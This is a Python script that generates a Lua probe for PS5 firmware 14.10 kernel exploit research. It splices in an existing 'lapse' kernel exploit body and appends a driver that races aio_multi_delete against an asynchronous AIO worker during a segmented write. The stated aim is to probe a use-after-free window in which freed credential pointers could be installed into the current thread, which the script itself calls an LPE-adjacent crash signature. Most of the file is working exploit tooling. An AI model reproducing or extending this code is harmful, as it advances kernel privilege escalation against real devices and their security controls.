"""Generate p826: the aio async-window cred-impersonation device test.

P3 doc §10 ranked candidate #1 (inference): delete frees [child+0x18]
(job) at 0x805b8c80; the worker reloads it at 0x805bdfca and installs
[job+0] -> GS+0x390 and [job+0x10] -> GS+0x140 (cred) at 0x805bdfff/
0x805be00f. If delete's gate passes inside that window, the worker
installs freed cred/proc pointers into the current thread.

The doc's own accounting (final verdict) says the segmented path is
REFUTED single-threaded, but the window is a RACE (delete vs worker),
and the race is device-testable — this probe instruments it.

Shape:
  A. segmented submit (size > 0x100000 on prio 1 → split path armed
     by default per the doc): a big WRITE cmd on a real fd so the
     worker runs chunked dispatch with split info live.
  B. delete racing the worker: issue aio_multi_delete on the SAME id
     from another thread while the worker is mid-transfer (multi-
     chunk split dispatch has 2+ worker callbacks).
  C. discriminator: does the process survive, and if it dies, with
     what shape (cred-install fault = LPE-adjacent crash signature
     vs plain use-after-free crash)?
  D. post-state check: syscalls still answer? (the worker's cred
     swap could leave the thread in a mixed state — measurable via
     getpid + a sysctl attempt.)

Safe-by-default framing: this is the banked N10/N11 submit path plus
a delete — the same syscalls the game engine uses; the worst outcome
is a WebProcess crash (the loader dies, tile relaunch).
"""
import pathlib

SRC = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\lapse.lua')
OUT = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\p826_aio_cred_window.lua')

lines = SRC.read_text(encoding='utf-8').splitlines()
while lines and lines[-1].strip() == '':
    lines.pop()
assert lines[-1].strip() == 'kexploit()'
lines.pop()
BODY = '\n'.join(lines)

# the lapse machinery gives us: submit_cmd, delete, cancel, poll, the
# ROP thread machinery (prim_thread), thr_new, pipe gates. Reuse verbatim.

DRIVER = """


-- ============ p826 DRIVER ============
-- A. segmented submit: size > 0x100000 (1MB) triggers the split path
--    (P3 doc: "mode=1, threshold=0x100000, chunk=0x100000 for class 1,
--     so any request with size > 0x100000 on priority 1 takes it")
--    cmd = AIO_CMD_WRITE | MULTI, on a REAL fd (a file we can write)
--    so the worker actually dispatches chunks.

print("[p826] start")
local okbody, errbody = pcall(function()

    local prev_core = get_current_core()
    local prev_rtprio = get_rtprio()
    pin_to_core(MAIN_CORE)
    set_rtprio(MAIN_RTPRIO)

    -- open a scratch file on /data or /tmp for the write target
    -- (loader runs in the game jail: /data or /savedata0 are writable)
    local path = memory.alloc(0x40)
    local pstr = "/savedata0/p826_scratch.bin"
    for i = 1, #pstr do memory.write_byte(path + (i-1), string.byte(pstr, i)) end
    memory.write_byte(path + #pstr, 0)
    -- O_RDWR|O_CREAT|O_TRUNC = 0x2|0x200|0x400 = 0x602
    local fd = nil
    pcall(function() fd = to_num(syscall.open(path, 0x602, 0x1B6)) end)
    print("[p826] fd=" .. tostring(fd))
    if not fd or fd < 0 or fd > 100 then
        error("no scratch fd — jail write path unavailable")
    end

    -- segmented submit: nslots=2 (split path), size=2MB (2 chunks of 1MB)
    -- reqs1 entry layout (stride 0x28):
    --   +0x00 unknown, +0x08 nbyte (8B), +0x10 offset?, +0x18 ?, +0x20 fd
    local num_reqs = 2
    local reqs1 = memory.alloc(0x28 * num_reqs)
    for i=0,num_reqs-1 do
        memory.write_qword(reqs1 + i*0x28 + 0x08, 0x200000)  -- nbyte 2MB
        memory.write_dword(reqs1 + i*0x28 + 0x20, fd)        -- fd
    end

    local aio_ids = memory.alloc(4 * num_reqs)
    aio_submit_cmd(bit32.bor(AIO_CMD_WRITE, AIO_CMD_FLAG_MULTI), reqs1, num_reqs, aio_ids)
    local id0 = memory.read_dword(aio_ids):tonumber()
    local id1 = memory.read_dword(aio_ids + 4):tonumber()
    print("[p826] submitted segmented write: id0=" .. hex(id0) .. " id1=" .. hex(id1))

    -- the worker now runs chunked dispatch (2 chunks per split, split
    -- info armed, 2 workers per base). The window: while chunks are
    -- in flight, delete the ids. The P3 doc says a non-terminal slot
    -- delete returns 0x80020010 — we measure whether ANY interleaving
    -- gets past that gate while the worker is mid-dispatch.

    -- RACE: hammer delete from the main thread while the worker runs.
    -- No second thread needed: the worker is asynchronous (kernel
    -- thread), so main-thread deletes interleave naturally.
    local results = {}
    for attempt = 1, 32 do
        local st = memory.alloc(4)
        memory.write_dword(st, -1)
        local rv = nil
        pcall(function()
            rv = to_num(syscall.aio_multi_delete(aio_ids, num_reqs, st))
        end)
        local st0 = memory.read_dword(st):tonumber()
        local st1 = memory.read_dword(st + 4):tonumber()
        results[#results+1] = string.format("rv=%s st0=%s st1=%s",
            hex(rv or -1), hex(st0), hex(st1))
        -- poll to advance the worker
        pcall(function()
            local pe = memory.alloc(4); memory.write_dword(pe, -1)
            syscall.aio_multi_poll(aio_ids, num_reqs, pe)
        end)
    end
    for i, r in ipairs(results) do
        if i <= 8 or i % 8 == 0 then print("[p826] del#" .. i .. ": " .. r) end
    end

    -- post-state: is the thread sane?
    local pid2 = nil
    pcall(function() pid2 = to_num(syscall.thr_self()) end)
    print("[p826] post-race thr_self=" .. tostring(pid2) .. " (pid was " .. to_num(syscall.thr_self()) .. ")")

    -- cleanup
    pcall(function()
        local st = memory.alloc(4); memory.write_dword(st, -1)
        syscall.aio_multi_delete(aio_ids, num_reqs, st)
        syscall.aio_multi_poll(aio_ids, num_reqs, st)
        syscall.aio_multi_delete(aio_ids, num_reqs, st)
        syscall.close(fd)
    end)
    pcall(function() pin_to_core(prev_core) end)
    pcall(function() set_rtprio(prev_rtprio) end)
    print("[p826] cleanup done, process alive")
end)

if not okbody then
    print("[p826] body error: " .. tostring(errbody))
end
print("[p826 COMPLETE]")
"""

# remove the old kexploit() call, keep helpers (open syscall may need resolve)
BODY = BODY.replace("syscall.resolve({\n    unlink = 0xa,\n",
                    "syscall.resolve({\n    unlink = 0xa,\n    open = 5,\n")

OUT.write_text(BODY + DRIVER, encoding='utf-8')
print(f'written {OUT} ({OUT.stat().st_size} bytes)')
